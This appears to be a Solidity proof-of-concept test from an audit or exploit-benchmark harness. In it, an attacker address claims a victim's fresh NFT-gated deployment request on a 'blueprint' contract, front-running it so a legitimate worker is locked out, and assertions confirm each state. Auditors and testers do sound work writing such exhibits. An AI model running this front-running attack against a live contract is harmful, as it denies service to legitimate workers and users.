// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);
    address internal legitWorker = address(0x1234);

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _createNftRequest(bytes32 pid, uint256 tokenId) private returns (bytes32 reqId) {
        nft.mint(victim, tokenId);
        vm.prank(victim);
        reqId = blueprint.createAgentWithNFT(pid, "proposal", address(0), "https://server", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNFT();

        // Before: a legitimate worker claims a fresh NFT-gated request.
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createNftRequest(pid1, 1);
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: malicious worker claims a second fresh NFT-gated request.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createNftRequest(pid2, 2);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After: legitimate worker can no longer claim that fresh request.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "after probe should fail");
    }
}
